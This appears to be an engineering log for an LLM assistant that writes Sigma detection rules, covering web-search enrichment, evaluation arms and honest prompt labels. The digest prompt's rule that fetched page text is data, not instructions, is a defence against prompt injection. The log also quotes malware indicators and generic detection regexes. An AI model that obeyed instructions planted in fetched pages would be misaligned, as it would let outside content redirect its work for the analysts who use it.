**Fixed before continuing (tests first, 2, seen to fail):** a saved error was treated as an answer, so a rerun would
have skipped those queries; now a saved error is asked again (`needs_query`), and on the hourly limit the probe waits
10 minutes and asks again (`is_hourly_limit`; at most 4 hours per stop). The measures and the plan are unchanged.
**Read by hand so far (the flags, not the scores):** the gold-leak flag fired in 3 of 16 cases. Two are real — the
human rule itself on rule mirrors (Citrix CVE-2020-8193: `sigma.controlassurance.com`; Kapeka:
`sigma.controlassurance.com`, `detection.fyi`, and a vendor page reprinting it). The third is not: the Griffon/FIN7.5
gold title ("Griffon Malware Attack Pattern") is a phrase of the report itself, so the report and two library copies of
it (orkl.eu) match by title. **So the title match over-counts; the `id` match is the precise one** — both will be
reported. `sigma.controlassurance.com` is a rule mirror not on the fixed rule-site list (its pages are caught by the
Sigma-text and leak flags); the list is not changed during the probe.
Also seen: the stage's query repeats a CVE ID taken from a URL in two cases (`cve-2023-36874 CVE-2023-36874`; the
builder's `set` keeps both spellings) — noted, not changed.
**Probe, second pass (2026-10-06, 09:00–10:09):** 25 more answered, then the hourly limit again (the probe waited
60 minutes), then **HTTP 429 "you have reached your web search session request limit"** — a second limit, not on
Ollama's pricing or docs pages (they mention only monthly usage and, on the free plan, 1 concurrent request); its reset
is unknown. **Free account: ~25 searches per hour and ~50 per "session".** The probe stopped as planned (3 errors).
Answered: **stage 32 of 60 planned, cve 18 of 38**; the rest can be asked later (a rerun resumes).
Added after the pass, before reading the measures (tests first, 2, seen to fail): the leak by `id` reported apart
(`gold_leak_id`, as promised above) and `--offline` (summarise the saved answers, send nothing). 786 pass.
**Measures (`probe_web_search.py --offline`; `eval/results/web_probe_tuning60.json`):**
- **stage (title) query, 32 cases:** 5 results each, median 0.94 s. **The report itself is among the results in 21 of
  32 cases** (24 results). Rule sites 3 results in 3 cases (`research.splunk.com` twice — another vendor's detection, not
  the gold; `detection.fyi` once); Sigma text 5 in 4. **Gold leak by id: 4 results in 3 cases** — Citrix CVE-2020-8193
  and two Kapeka rules, all from rule mirrors (`sigma.controlassurance.com` 3, `detection.fyi` 1); by title 8 results in
  4 cases (the extra: Griffon/FIN7.5, whose title is a phrase of the report). **Of 72 human values the reports lack, the
  results hold 26; without leaks, rule sites and Sigma text, 15, in 6 cases** (3CX 1 of 1, PrintNightmare 2 of 2,
  DarkGate 4 of 4, Kapeka 3 of 5 and 4 of 9, Fortigate 1 of 2). Techniques the reports lack: 32; results hold 6;
  clean 4, in 4 cases.
- **cve query, 18 cases:** NVD 28 of 90 results, then Rapid7, cve.org, Microsoft, Tenable. **No leak, no rule site, no
  Sigma text.** Of 37 human values the reports lack, the results hold **1**; techniques 0 of 20.
- Offline, all 60: the stage's query holds a CVE ID in 18; the report mentions one in 38 (**22 mention none**).
Read by hand (descriptive): The DFIR Report's own page (BumbleBee) carries Sigma rules of its own — the source can
itself publish detections. `research.splunk.com` came up for both CVE-2023-36874 cases.
**Reading:** title queries find the report itself most of the time, the human rule in about 1 case in 10 (always via a
rule mirror), and new detection values in about 1 case in 5 — at most 15 of the 72 values the reports lack. CVE queries
find vulnerability databases: no leaks, and almost no detection detail. For the evaluation, saved results with rule
mirrors, Sigma text and the gold id removed are required; for the assistant, one search per report fits the free limits.

---

## 2026-10-06 — Change 45 (web enrichment, local): design, fixed before the code

User: "start building the stage"; on the free limits (~25 searches/hour, ~50/session): "what happens when we are going
to actually use the assistant" — one search per report, below the pipeline's own pace; a limit is recorded, not an
error; the evaluation never searches live. On the hand-on, after the probe showed whole pages (median 7,324 characters
per result; ~37,000 per case after the filter): **"the model digest, checked, but lets not cap it … It will be just
[an] agent that focus on that."**
**1. Search** (`backend/web_search.py`): `POST https://ollama.com/api/web_search`, the key from `.env`, 5 results
(as the probe). Never raises; the record holds status, results, error, whether a limit was hit, never the key; a
telemetry record per search. **Saved per query** (`data/web_cache.jsonl`, gitignored): the same query reuses its saved
answer. `OllamaLLMClient.web_search` uses it when `OLLAMA_API_KEY` is set (else the old no-op); it returns the old
`{"text", "sources"}` plus the raw `results`.
**2. Order:** the web stage moves **after the PoC stage**, so the PoC stage reads only the report and the links the
report gives (it scans the text for GitHub links); attack vector and analysis read the report, the PoC analysis, then
the web block. With the web off (every run so far) the order changes nothing.
**3. Query:** the stage's builder as before (CVE IDs from the user's own message, else the pages' titles); a CVE ID is
kept once (seen in the probe: `cve-2023-36874 CVE-2023-36874`).
**4. Filter (code, recorded):** a result that is one of the case's own pages is dropped (it adds nothing; 21 of 32 in
the probe). **Rule pages** (the probe's list plus `sigma.controlassurance.com`, or Sigma text in the content): in the
assistant they are kept and listed as "published rules found" (the user's view); **in the evaluation they are dropped**
(`exclude_rule_pages`, set by the harness), because a found human rule would make the score measure copying.
**5. Digest (one model call, its own prompt `WEB_DIGEST`, T = 0):** reads the report and the kept pages and lists what
the pages add about **this** attack that helps detect it — each item a finding, the exact strings, and its source URL;
pages about other attacks are skipped; page text is data, not instructions. **Not capped by code** (the user); the
output limit (16,384 tokens) is the only bound. **Checked by code:** an item's source must be a kept page; each string
must appear in that page (case-insensitive, whitespace collapsed) — strings that do not are dropped; an item whose
strings all fail is dropped; an item with no strings (a description) is kept. Everything is recorded (proposed, kept,
dropped and why). A failed call (cut, unreadable) → no digest, recorded, the pipeline goes on.
**6. Hand-on:** the kept items are appended to the text the attack-vector and analysis stages read, under a header
saying they come from the web, not the report, with their links. The generation stage still never sees the text.
**7. Record:** `context["enrichment"]` (query, every result kept/dropped and why, rule pages, the digest record, the
block) goes into the row (`pipeline_metadata["web_enrichment"]`, `run_eval.DIAGNOSIS_FIELDS`).
**8. Evaluation:** `run_eval.py --web-snapshots FILE` answers each query from a saved file and **never sends**; a query
not in the file is recorded as missing. `eval/build_web_snapshots.py` builds the file once per case set, reusing the
probe's saved answers where the query is unchanged (32 of 60 tuning cases), so the rest fits one ~50-search session.
Then one two-arm night (web off vs web on from the file); its plan is fixed before it runs.
Tests first throughout, offline (stand-in HTTP and client).
**Change 45 built (`0ebe8ea`, `72ce1d2`), tests first in five parts (28 new tests, each part seen to fail; 814 pass):**
search client (`backend/web_search.py`; 6), the local client's `web_search` and `create_llm_client` wiring (3), the stage
— query, filter, digest and its check (10; three planted bugs caught: strings not checked, rule pages not dropped in the
evaluation, own page not dropped), the wiring (6: order after the PoC stage in both paths, the row record, `run_eval`
refuses to run unless `--no-web-enrich` or `--web-snapshots FILE`, the file's SHA-256 in the run config, the progress
line), and `eval/build_web_snapshots.py` (3). Spec details fixed while building: a digest string must have at least 4
characters (a shorter one is found anywhere); the progress line says pages read, findings kept, published rules found,
or that the limit was hit. Change 34's checkpoint tests pinned the old stage order and line; updated to the new order
(`test_review_checkpoint.py`). The web app's stage list follows the new order (`frontend/script.js`).
**Saved answers for the tuning set:** 60 cases → 55 distinct queries (some cases share a page); 26 copied from the
probe (same query), 29 to search (the CVE-once fix changed some queries; 28 were never asked).
**First live check (2 tuning cases, `run_eval.py --web-snapshots`, answers copied from the probe; scratch output, not
a measurement):** both rows complete. CISA/HiatusRAT: 5 results, own page dropped, 4 pages read; the digest proposed
10 items, kept 9 (dropped: one citing a page not given, and four port numbers under 4 characters); 1,107 tokens, 24 s.
Read by hand: the items describe the HiatusRAT IoT campaign the pages were about (ports, Hikvision models, CVEs),
while this case's gold rule is CVE-2024-35250 from the same multi-topic report; some "strings" are words, not detection
strings (`Hikvision`, `command injection`) — they pass the check because they are in the page. **The Slingshot APT
FAQ: every digest attempt stopped at the 16,384-token output limit** (3 × ~400 s; no digest). From the recorded tails:
not a loop — one item per Slingshot module name from Kaspersky's 40-page PDF, each repeating the PDF's 140-character
URL.
**Fixed (tests first, 5, seen to fail; not a cap — the user: no cap):** pages are cited by number (`[1]`, `[2]`), and
strings of one kind from one page share an item (prompt); `OutputLimitReached` carries the last cut answer
(`partial`), and **a cut digest keeps its complete items** (`complete_items`), checked like any other (recorded as
`cut`). 819 pass. Rerun of the same 2 cases started.
**Second live check (same 2 cases, after the fix above):** neither digest was cut (993 tokens / 23 s; 1,360 / 39 s), but
**every item was dropped as "source is not a kept page"** — the model cited pages as lists (`[4]`, and `[1, 2, 4]` for
a finding from several pages). The spec had not foreseen it. **Fixed (test first, seen to fail):** a source may be a
number, `"[n]"` or a list; a string is kept if it is in any cited page; the kept item records every cited URL.
**Third live check:** HiatusRAT 10 of 10 items, 26 strings (dropped: 4 short ports, 1 device model not in the page);
Slingshot 15 of 16 items, **46 strings** — the mutex `Global\{6D29520B-…}`, the abused drivers (`Goad.sys`,
`SpeedFan.sys`, `Sandra.sys`, `ElbyCDIO.sys`), `wcp.dll`, YARA strings — none cut. Six Slingshot strings were dropped
though real: the YARA file writes `\\\\.\\amxpci` for `\\.\amxpci`, and the PDF's text splits a path
(`5.20- 43520 3610090039`); one dropped string was a real paraphrase. **Fixed (test first, seen to fail):** strings are
compared with whitespace ignored and a backslash run read as one (the characters must still match in order); a
paraphrase is still dropped. 821 pass.
**Saved answers for the tuning set complete:** 29 searched (once past the hourly limit), 26 copied from the probe →
`eval/web_snapshots/tuning60.jsonl` (55 queries; local, gitignored, recorded in each run's config by SHA-256).

---

## 2026-10-06 — Change 45: the two-arm run's plan (tuning set) — fixed before the run

User: "push it and prepare the run"; on the limits: "when it hit the quota … it can just continue" — the stage already
does (records the limit, goes on without web results; tested); the snapshot builder now also waits out the session
limit (`0a82353`). New measuring tool, before the run: `eval/web_effect.py` (tests first, 6, seen to fail; 828 pass).
**Code:** one frozen worktree, `../SigmaAssistant-c45` at this plan's commit; both arms run from it.
**Arms** (same night, together; the 60 tuning cases, `--sample 60 --seed 0`, `run_resilient`, one run each):
- **A — web off:** `--no-web-enrich` → `c45A_tuning60.jsonl`.
- **B — web on, from the saved answers:** `--web-snapshots eval/web_snapshots/tuning60.jsonl` (SHA-256
  `d9f72b9c2a436e08716f126ee8c87e6d2c97b85387f32f46507a1fe37b4ecc14`; 55 queries; rule pages dropped; nothing sent)
  → `c45B_tuning60.jsonl`.
**Primary:** **S5vu** (detection values as the user gets it), B − A, paired, bootstrap 95% CI (`compare_arms.py`) —
chosen because the probe's measurable gain was the human's values the report lacks (15 of 72 in 6 of 32 cases).
**Mechanism (`web_effect.py`):** the human values the report lacks that the first rule has, A vs B (and per case: more
in B / fewer); the new web strings the first rule uses, and any rule.
**Secondary and guards (`compare_arms.py`, incl. its ATT&CK measures):** S4 and S4 by parent, S3u (the risk seen in the
live check: pages about another topic of a multi-topic report), S5u, S1, S3, S5, S5v, rules per case, time, tokens; the
digest's record (cases with a digest, cut digests, strings kept and dropped); **leaks** — kept pages holding the gold
id (expected 0; if any, the comparison is also reported without those cases).
**Gate:** S5vu B − A > 0, the mechanism higher in B (human values the report lacks found by the first rule), and
neither S3u nor S1 lower with a 95% CI entirely below 0.
**Then:** whether to confirm on fresh cases is decided with the user after the result (their time). If the gate fails,
the web stage stays in the assistant (the user's choice: context for the analyst) without a claim of better agreement,
and the evaluation's default stays `--no-web-enrich`.
**Disclosed before the run:** the pages were searched in October 2026 for reports up to years older; the human rule
itself is dropped (rule pages, and its id is checked), but later write-ups may carry detection knowledge that did not
exist when the report came out. The result is an upper bound on what a search adds for a brand-new report.
Both arms also record the analysis stage's cut answers (#7).
**Run started 2026-10-06 15:27 EDT** (user: "push it and before you start the run …"): preflight passed in the worktree (tunnel,
model, context, 828 tests, smoke CITABLE); both arms from `46da793`, together, in the user's terminal (tabs "C45 arm A
(web off)", "C45 arm B (web on, saved)"); B's config records the saved file and its SHA-256 (matches the plan). Two
stuck background wait loops of mine (`until ! pgrep -f …` matching their own command line) were stopped first; they
only slept.
**Run interrupted (disclosed):** ~16:06–16:20 EDT the connection to the Spark dropped mid-case (APIConnectionError);
both arms stopped at the same case (7 of 60, `76bc1601`; its row not written) after **6 rows each, 0 errors**, and
`run_resilient` gave up when the tunnel could not be rebuilt within its window. At 20:58 the user reconnected the VPN:
the VPN interface is up (utun4) and routes to the Spark, but the Spark's SSH port did not answer for several minutes —
the arms are resumed together (same commands) as soon as it answers. No row or score was read.
At 21:33 the Spark still did not answer (SSH port, ping), while USF's DNS servers answered through the VPN — so the VPN
works and the Spark itself was unreachable. **User: "lets just stop for today"** — the arms stay at 6 of 60 each and
resume together tomorrow with the same commands (the run plan above is unchanged).

---

## 2026-10-07 — Change 46 (the assistant): rules first, the analyst's corrections after — design, fixed before the code

User (offline day, the Spark unreachable): "remember I want to restructure our assistant where the human input is
included after the rule is generated". Choices (asked): **after the rules, "correct and regenerate"** only (editing the
YAML and asking the assistant to revise a rule: not now); **the review-before-generating checkpoint is removed from the
screen**; **both versions kept** and shown, the analyst saves the one they want. Matches the professor's "automate more,
human only when needed" (2026-09-28).
**Flow:**
1. **The pipeline runs to the rules on its own** — `PipelineOrchestrator.analyse_then_generate`: the analysis events, a
   `checkpoint` (the analysis saved, as Change 34), then generation from the **same** context with no review — the
   one-pass stream's stages and calls without its old feedback step. **The first rules the analyst sees are what the
   evaluation measures** (`run_sync`'s stage sequence; pinned by tests: same calls, generation sees no analyst decision).
2. **The session** keeps the analysis (saved at the checkpoint) and each **version** of the rules: version 1 =
   automatic; "Regenerate with my corrections" = Change 34's `/generate_stream` from the saved analysis with the analyst's
   review → version 2, 3, …; no new analysis. An analysis can now be generated from again (was: once). A failed
   regeneration leaves the versions as they were.
3. **The screen:** the rules first, labelled "Version n" (1: automatic; n ≥ 2: with your corrections, listed); under them
   the Analysis panel with Change 34/35's controls (confirm / reject / restore, the log source among SigmaHQ's, a note)
   and "Regenerate with my corrections". Every version keeps its own save buttons. The `review: true` path (review before
   generating) stays in the API and its tests, off the screen.
**Evaluation:** the harness (`run_sync`) is untouched. The simulated analyst (plan 5.3: generation from the saved
analysis with the gold log source as the analyst's choice, S5 +0.144 [0.056, 0.241]) is exactly this flow's correction
step, so it now measures "correct and regenerate".
Tests first, offline (fake stages as Change 34's tests; the session functions; the screen checked in the browser with
one real report once the Spark is back).
**Change 46 built (offline; tests first, 13 new, each seen to fail; 841 pass):** `analyse_then_generate` (orchestrator;
5 tests: analysis → checkpoint → generation with no stop and no feedback step; generation sees no analyst decision; the
first rules equal the one-pass stream's; one retry on errors as before; a correction regenerates without analysing
again). Sessions (8): `first_pass_events` (the analysis saved at the checkpoint, not sent; version 1; a failure before
the checkpoint is a plain message, after it the analysis is kept to generate again), versions on every generation
(`finish_generation` returns the number), regeneration allowed from a generated analysis (not while one runs), a failed
one leaves the versions as they were, `corrections_summary` (the corrections behind a version in words, saved with it
for a reload), `saved_analysis_metadata`. Change 34's test "an analysis is generated from once" now reads "cannot start
again while being generated from" (by design). `/analyze_stream` without `review` runs the new flow; `/generate_stream`
returns the version, the corrections and the saved analysis's panel data. The screen: the whole pipeline's progress,
then "Version n · automatic / with your corrections: …" above each set of rules, and the Analysis panel showing the
**saved analysis** (the corrections refer to its items by position) with the latest version's own record of the
corrections and their check; button "Regenerate with my corrections". Cache tags of `script.js`/`style.css` bumped.
**Checked in the browser, offline** (the web app starts without the Spark; only GET requests made): no script errors; an
old Change 34 session whose analysis was generated now opens with the corrections and the regenerate button; the version
label rendered (inserted by hand, not saved). **Not yet checked live:** a real first pass and a regeneration (needs the
Spark).

---

## 2026-10-07 — Change 45 run: the Spark still unreachable in the morning

09:44 EDT, user on the VPN: the VPN works (USF DNS answers through `utun4`, the same VPN address as while
the run worked yesterday), but the Spark answers neither SSH nor ping, as since ~16:10 yesterday. From
outside, a stopped machine and a firewall that drops our traffic look the same (September: weeks lost to a DROP rule
on a machine that was up) — the user is asking whoever runs the Spark. The run stays at 6 of 60 per arm; a watcher
restarts it once the Spark answers. Nothing read.
**Confirmed (user, 2026-10-07, from the lab):** "the spark is down, they are working on it." The run resumes when it
is back — after a preflight; whether it was restarted or changed is recorded then (answers depend on the server's state,
P-B), and the 6 cases per arm already run were on the server as it was before the outage.

---

## 2026-10-07 — Change 47 (the assistant): edit a rule's YAML, checked on every edit — design, fixed before the code

User (the Spark down): "do the YAML editing with instant validation". The design's Phase C (`ASSISTANT_DESIGN.md` §4, §6,
decision 3: "pySigma validation itself is automatic on every edit — no button"). No model call, so it works and is fully
checkable without the Spark.
**The check** (`backend/rule_check.py`, `check_rule(text)`): the **pipeline's own deterministic validation** — pySigma
parse, condition resolution, the 31 core validators (the body of `ReviewStage._validate_rule`, moved unchanged to
`stage_review.validate_rule_text` so the pipeline and the editor share one check) — plus **one warning**: the rule's log
source is not one SigmaHQ's rules use (`sigma_logsource.on_table`; the former plan step 2.5). Returns valid (no error),
the issues (error / warning, message), the title and the log source. Nothing is changed in the rule — the check reports.
**API:** `POST /validate_rule {content}` → the check. Saving (`POST /rules`, `PUT /rules/{id}`) runs the same check and
returns it with the rule; an invalid rule is still saved (the analyst decides), and says so.
**Screen:** (1) every generated rule gets **"Edit"** next to Save / Download: an editor under the rule, checked as you
type (on a short pause), with "Save to library"; (2) the Library's editor gets the same live check.
Tests first, offline; the screen checked in the browser (no Spark needed).
**Change 47 built (tests first, 6, seen to fail; 847 pass):** `ReviewStage._validate_rule`'s body moved unchanged to
`stage_review.validate_rule_text` (the 16 existing validation tests pass unchanged; a test pins that the editor and the
pipeline give identical results); `backend/rule_check.py` adds the SigmaHQ-log-source warning; `POST /validate_rule`;
`POST /rules` and `PUT /rules/{id}` return the check with the rule (an invalid rule is still saved and the screen says
so). Screen: "Edit" on every generated rule (an editor under it, checked 0.4 s after typing stops, an older answer never
replaces a newer one; Save to library / Download / Close); the Library editor checked on load and as you type.
**Checked in the browser, offline (nothing saved):** under a 5-rule message the editor opened "Valid Sigma rule";
typing a condition with an undefined selection and a misspelled category gave "Not valid · 1 error · 1 warning" with
both messages; the Library editor: valid on load → 2 errors after breaking the condition → valid again when restored.
**Found while checking and fixed (CSS only):** the generated-rule list's rows stuck out of the message (the inherited
`flex-wrap: wrap` let each row take its full natural width, so long titles never ended in "…" and the buttons fell
under the Analysis panel — before Change 47 too); the full title now shows on hover. Cache tags bumped.

---

## 2026-10-07 — #6 (honest labels, fewer imperatives): measured on today's prompts and runs (post-hoc, offline)

User: "do … the second step". The prompt review (2026-09-26, `PROMPT_REVIEW.md` P2, P3) found model-made inputs handed
on as facts and many competing capitalised orders; re-measured on today's code, two new tools (tests first, each seen
to fail):
**Capitalised orders** (`eval/prompt_imperatives.py`, 2 tests): `RULE_GENERATION` **19** (MUST 10, NOT 5, NEVER 2,
MANDATORY 1, AT LEAST 1); `ATTACK_VECTOR_EXTRACTION` 9 (REQUIRED 6, MUST 2, NOT 1); the blocks code adds — kill-chain
(2+ stages) 3 ("MANDATORY", "AT LEAST"), coverage retry 3 ("MUST literally contain each of them"); analysis 1, review 1;
all 36. The labels in question, verbatim: "Payload Signatures (strings/patterns a real attacker MUST produce — prefer
these in detection)"; the attack-vector stage's "payload_signatures … (REQUIRED …) List of 1-8"; the retry's "at least
one rule MUST literally contain each of them".
**Payload signatures vs the report** (`eval/signature_grounding.py`, 4 tests; the text the pipeline read, PoC files
included; regex escapes, defanging, case and doubled backslashes ignored — the doubled-backslash rule was added after
reading the first output, where real Windows paths had counted as absent; numbers below are after it). Six runs of
today's pipeline (`c42A/B/C_tuning60`, `c41A_confirm_r1–r3`):
- **not in the report: 41, 41, 37, 46, 40, 44 signatures (15–18%)**; marked `inferred_from_class` (as the prompt asks
  for a pattern from general knowledge): **0, 0, 1, 0, 0, 1**.
- **used by a rule** (the pipeline's coverage record): not in the report **25/41, 26/41, 25/37, 33/46, 33/40, 32/44
  (61–83%)**; in the report 114/158, 126/157, 118/161, 162/194, 162/194, 160/195 (72–84%); regex "in parts" 9–15 of
  26–35 (35–48%).
Read by hand (18 random "not in the report", `c42B`): generic class-level patterns presented as the attacker's —
`cmd /c`, `macro`, `npm install`, `$(`, a lone backtick, `<script.*>.*<\/script>`, `\$\{.*\}`, `java.lang.String`,
`Content-Type: application/octet-stream` — several used by rules; and some specifics not in the text.
**Reading:** about one signature in six is not in the report, the stage almost never says so, and the rule writer uses
those as readily as the supported ones — consistent with labels that present every signature as what an attacker
"MUST produce". Post-hoc; a design (honest labels; ordered instructions) is drafted for the user before any change.
**The Spark is back (2026-10-07 14:57 EDT, user on the VPN).** It **was restarted**: up 3 h 40 min at 14:58 (booted
~11:18); **Ollama 0.34.1 as before, `qwen3-coder:30b` the same model file (`06c1097efce0`)**; 4 users logged in, load
0.2. Tunnel rebuilt (keepalives), preflight in `../SigmaAssistant-c45` (`46da793`, no edits) passed — tunnel, model,
context 262,144, 828 tests, smoke CITABLE. **Disclosed for the comparison:** cases 1–6 of both arms ran before the
restart, cases 7–60 after it; both arms see each server state equally (paired by case), but answers depend on the
server's state (P-B), so the two segments are reported apart as well as together. Both arms resumed together with the
same commands.

---

## 2026-10-07 — Change 48 (#6 A): honest labels for the payload signatures — design, fixed before the code

User: "A alone first" (the ordered instructions, B, come later as their own change). From the measurement above: one
signature in six is not in the report, the stage almost never marks it inferred, and the rule writer uses those as
readily as the supported ones. Wording only — no code path changes (the formatter already shows each signature's quote
or `inferred_from_class`; an empty list is already handled: "No explicit payload signatures identified."):
1. **Attack-vector prompt, §3:** "Payload signatures (REQUIRED …) List of 1-8" → **0–8**; only patterns the text or the
   PoC shows; a pattern known from the vulnerability class but not shown in the text gets `derived_from:
   "inferred_from_class"`; an empty list is right when the text shows no concrete pattern; "real attackers MUST
   produce" → "a real attacker cannot avoid producing" (plain words). The other "REQUIRED" field headers stay (they name
   required output fields, not claims about the content; B).
2. **Rule writer's prompt:** the heading "Payload Signatures (strings/patterns a real attacker MUST produce — prefer
   these in detection)" → **"Candidate patterns (proposed by the attack-vector stage, each with where it would be seen
   and the quote it came from; use those the report supports — one marked inferred_from_class is a general pattern of
   the vulnerability class, not something this report shows)"**; instruction 3 → prefer the candidates whose quote shows
   they come from the report; use an inferred one only where the report describes that behaviour. Instruction 2's
   "payload signatures" → "candidate patterns" (its MUST stays: B).
3. **Coverage retry block:** "at least one rule MUST literally contain each of them" → **"use each one the report
   supports; leave out one that is too generic or that the report does not show"**. The retry's trigger (code) is
   unchanged.
**Measured later** (a two-arm tuning run, plan fixed before it — the Change 45 run has the Spark tonight): mechanism —
signatures not in the report and their use by rules (`signature_grounding.py`; expected: fewer used), signatures marked
`inferred_from_class` (expected: more); primary and guards fixed in that plan.
**Change 48 built (tests first, 4, seen to fail; 857 pass):** the three wordings as designed. Updated with it: two tests
that split the generation prompt at the old heading "### Payload Signatures" (`test_first_rule_absent_fields.py`,
`test_first_rule_logsource.py`) and the order counter's check of the retry block (`test_prompt_imperatives.py`).
Capitalised orders (`prompt_imperatives.py`): 36 → 31 (generation 19 → 18, attack vector 9 → 7, retry 3 → 1). Not
measured yet; the Change 45 run has the Spark tonight (its frozen worktree does not include Change 48).

---

## 2026-10-07 — Change 46: live check (one real report, one correction) — passed

User: "do the live check now". Web app from `main` (`abfd380`'s backend, loaded before Change 48), the Spark shared with
the Change 45 run; report https://www.openwall.com/lists/oss-security/2019/10/14/1 (sudo CVE-2019-14287).
**First pass:** progress through every stage in the new order (PoC, then web enrichment); **the live web stage: one
search, "4 pages read of 5 results; 5 findings kept"**; then **"Version 1 · automatic"**: 3 rules, all
`process_creation / linux`; the corrections panel opened ("Regenerate with my corrections"). The analysis listed
**T1548.004 "Elevated Execution with Prompt"** (a macOS technique; the right one for sudo is T1548.003), and version 1's
review note said it "retained T1548.004 which correctly maps to bypassing runas restrictions".
**Correction:** T1548.004 rejected → regenerate. Only generation ran (no new analysis); one coverage regeneration
followed (as the pipeline does). **"Version 2 · with your corrections: rejected 1 technique"**: 3 rules tagged
`attack.t1548`, `attack.t1068` — none T1548.004; the panel: "Checked: the log source and techniques follow your review."
Version 1 stays above.
**Observed, for the user:** (1) a new correction round starts from the saved analysis with no corrections pre-filled — a
version 3 would need T1548.004 rejected again (as built: each round = saved analysis + that round's corrections);
(2) rejecting a wrong technique does not add the right one — adding values is not built. **Fixed:** the first pass's
progress list no longer shows "Check Against Your Review" (it only runs after corrections). A session with the two
versions was saved in `data/sessions.json` (the live check's own).

---

## 2026-10-07 — Change 46 follow-up: the corrections are carried into the next round

User: "carry corrections forward". Each version records its corrections by value (`analyst_review`); the controls refer
to the saved analysis by position. `analyst_review.review_from_record(record, saved analysis)` maps them back (copies
rejected with a string are not decisions of their own — `apply_review` derives them again); each saved version keeps
the result (`carry_review`) and `/generate_stream` returns it; the screen starts the next round with them marked and
says so ("Your corrections from the last version are already marked"). Tests first (9, each seen to fail; among them a
**round trip** — apply a review, take its record, map it back: the same review — for each kind of correction); one
older test pinning a saved version's exact contents updated. 866 pass.
**Live check** (the sudo session, the Spark shared with the Change 45 run): T1548.004 rejected and a note → **version 3
"with your corrections: rejected 1 technique; note: Linux hosts only"** (saved `carry_review`:
`{"techniques": {"0": "rejected"}, "note": "Linux hosts only"}`); the next round opened with T1548.004 rejected and the
note filled — **and the same after a page reload**. Versions saved before this change carry nothing (no `carry_review`).
**Run interrupted again (disclosed):** ~16:05–16:20 EDT the tunnel dropped and could not be rebuilt within
`run_resilient`'s 10-minute window; both arms gave up (A after 13 rows, B after 11; 0 errors in any written row; the
case each was on was not written). The Spark itself was fine (no new reboot, up 5 h 07 min at 16:25; Ollama serving,
HTTP 200 on the machine): an outage on the VPN–Spark path, recovered by 16:24. The Change 46 check's regeneration hit
the same outage (below). Tunnel rebuilt; both arms resumed together ~16:30 with the same commands (A 47 to go, B 49) —
the frozen code passed its preflight at 15:05. Cases are paired by `rule_id` at the end, so the arms need not be in step.
**Found in this live check and fixed: a generation with no rules was saved as a version.** The regeneration for version
3 ran during the 16:05–16:20 outage: generation failed twice ("APIConnectionError"), 0 rules, and the error text was
saved as "Version 3 · with your corrections: …". Now **no rules, no version** (`review_sessions.record_result`,
`generation_failure`: `pre_review_rules` present and empty; the reason is the last recorded generation error): the
versions stay as they were, the analysis and the corrections are kept, and the screen says "The rules could not be
written (…). The analysis and your corrections are kept - regenerate to try again." — on regeneration and on the first
pass (the analysis then waits to be generated from). Tests first (3, seen to fail); 869 pass. The live check's session
keeps its version-3 record as it was saved (the evidence).

---

## 2026-10-07 — Change 48: the two-arm run's plan (tuning set) — fixed before the run

User: "go with your recommendation" — Change 48 makes the labels honest; **it is kept if its mechanism moves and
nothing gets worse** (not on a score gain, which would be a bonus).
**Arms** (frozen worktrees; same night, together; the 60 tuning cases, `--sample 60 --seed 0`, **`--no-web-enrich`** —
the web stage is tested separately (Change 45); `run_resilient`; one run each):
- **A** — branch `c48-before` (never merged): this plan's commit with Change 48's wording taken back (`prompts.py`,
  `domain_knowledge.py` as before `95eb07d`; its tests as before) → `../SigmaAssistant-c48A`, `c48A_tuning60.jsonl`.
- **B** — this plan's commit (Change 48 in) → `../SigmaAssistant-c48B`, `c48B_tuning60.jsonl`.
The arms' `backend/` must differ only in Change 48's wording (checked with `git diff` before the run).
**Gate — keep Change 48 if both hold:**
1. **Mechanism:** the payload signatures **not in the report that a rule uses** (`signature_grounding.py`, summed over
   the cases) are **fewer in B than in A**.
2. **No harm:** none of **S3u, S5u, S5vu, S1, S4** has a paired 95% CI (`compare_arms.py`, bootstrap 10,000, seed 0)
   **entirely below 0** (B − A).
**Reported, not gating:** signatures not in the report (count, share), marked `inferred_from_class`, used shares;
coverage regenerations (rows with `generation_retried`); rules per case; seconds; tokens; the rest of `compare_arms.py`.
**Expectation, written before the run:** fewer unsupported signatures used and more marked inferred; the scores within
run-to-run noise. **When:** after the Change 45 run frees the Spark, on the user's go.
**Arms ready:** A `e3d0ec0` (branch `c48-before`) at `../SigmaAssistant-c48A`, B `579e185` at `../SigmaAssistant-c48B`
(data links as the other arms). Checked: A's `backend/` differs from B's by exactly Change 48's lines (the patch of
`95eb07d`, reversed); tests from each arm's own folder — A 865 pass (Change 48's 4 tests absent), B 869 pass. Not started.

## 2026-10-07 — Change 45 run: third interruption (Spark unreachable from ~20:00); paused

**Run interrupted a third time (disclosed):** the last rows were written at 19:53 (B) and 19:54 (A); the next case of
each arm then failed on every LLM call ("Connection error"), and `run_resilient`'s tunnel rebuild (10 × 60 s) gave up
on both. Rows so far: **A 43/60, B 36/60, 0 errors in any written row**; the case each was on was not written
(A `32b5db62…`, B `e710a880…`), so a rerun resumes there. Checked 22:08: the USF VPN is up (utun4, route to the Spark
through it) but the Spark answers neither SSH nor ping — the same picture as 2026-10-06 evening, when
the Spark itself turned out to be down. Cause not known yet (the user will ask the lab). **On return:** preflight in
`../SigmaAssistant-c45`; record whether the Spark was restarted or changed (Ollama version, model id `06c1097efce0`);
then rerun the same two commands together. If it was restarted, the rows after it are a third segment, reported apart
as well as together (as cases 1–6 vs the rest). No scores read.

## 2026-10-08 — The Spark: one request at a time from now on (lab's advice); the Change 45 run resumes interleaved — fixed before it resumes

**The lab's finding (relayed by the user, 2026-10-08):** the Spark's logs show no software fault at either halt
(2026-10-06 ~16:05, 2026-10-07 ~20:00) — no out-of-memory, no GPU error, no overheating — but the sustained
web-enrichment runs look like the trigger of a power/firmware-level halt. Their scale-down while they look for the real
fix: cap Ollama's context (now 256K, the server's setting; our code sets none) to ~128K, and send one request at a time.
**User's decision:** one request at a time. (The context cap is the lab's to set on the server.)

**What "one request at a time" means here:** the pipeline already makes its LLM calls one after another (checked: no
threads, pools or `gather` in `backend/`, `eval/run_eval.py` or `eval/run_resilient.py`, in `main` and in the C45
worktree), so it is one `run_eval` process talking to the Spark at any moment — never two arms at once (until now each
two-arm run had its arms in parallel: two requests at a time; the C42/43 run three), and no use of the web app while a
run is going.

**The Change 45 run's remaining cases** (A 43/60, B 36/60; checked: each file holds exactly the first 43 / 36 cases of
the `--sample 60 --seed 0` order) run **interleaved, one case at a time**: B alone up to case 43, then case 44 of A,
case 44 of B, case 45 of A, … to 60 — the same commands as before plus `--limit k` (cases are taken in the sample's
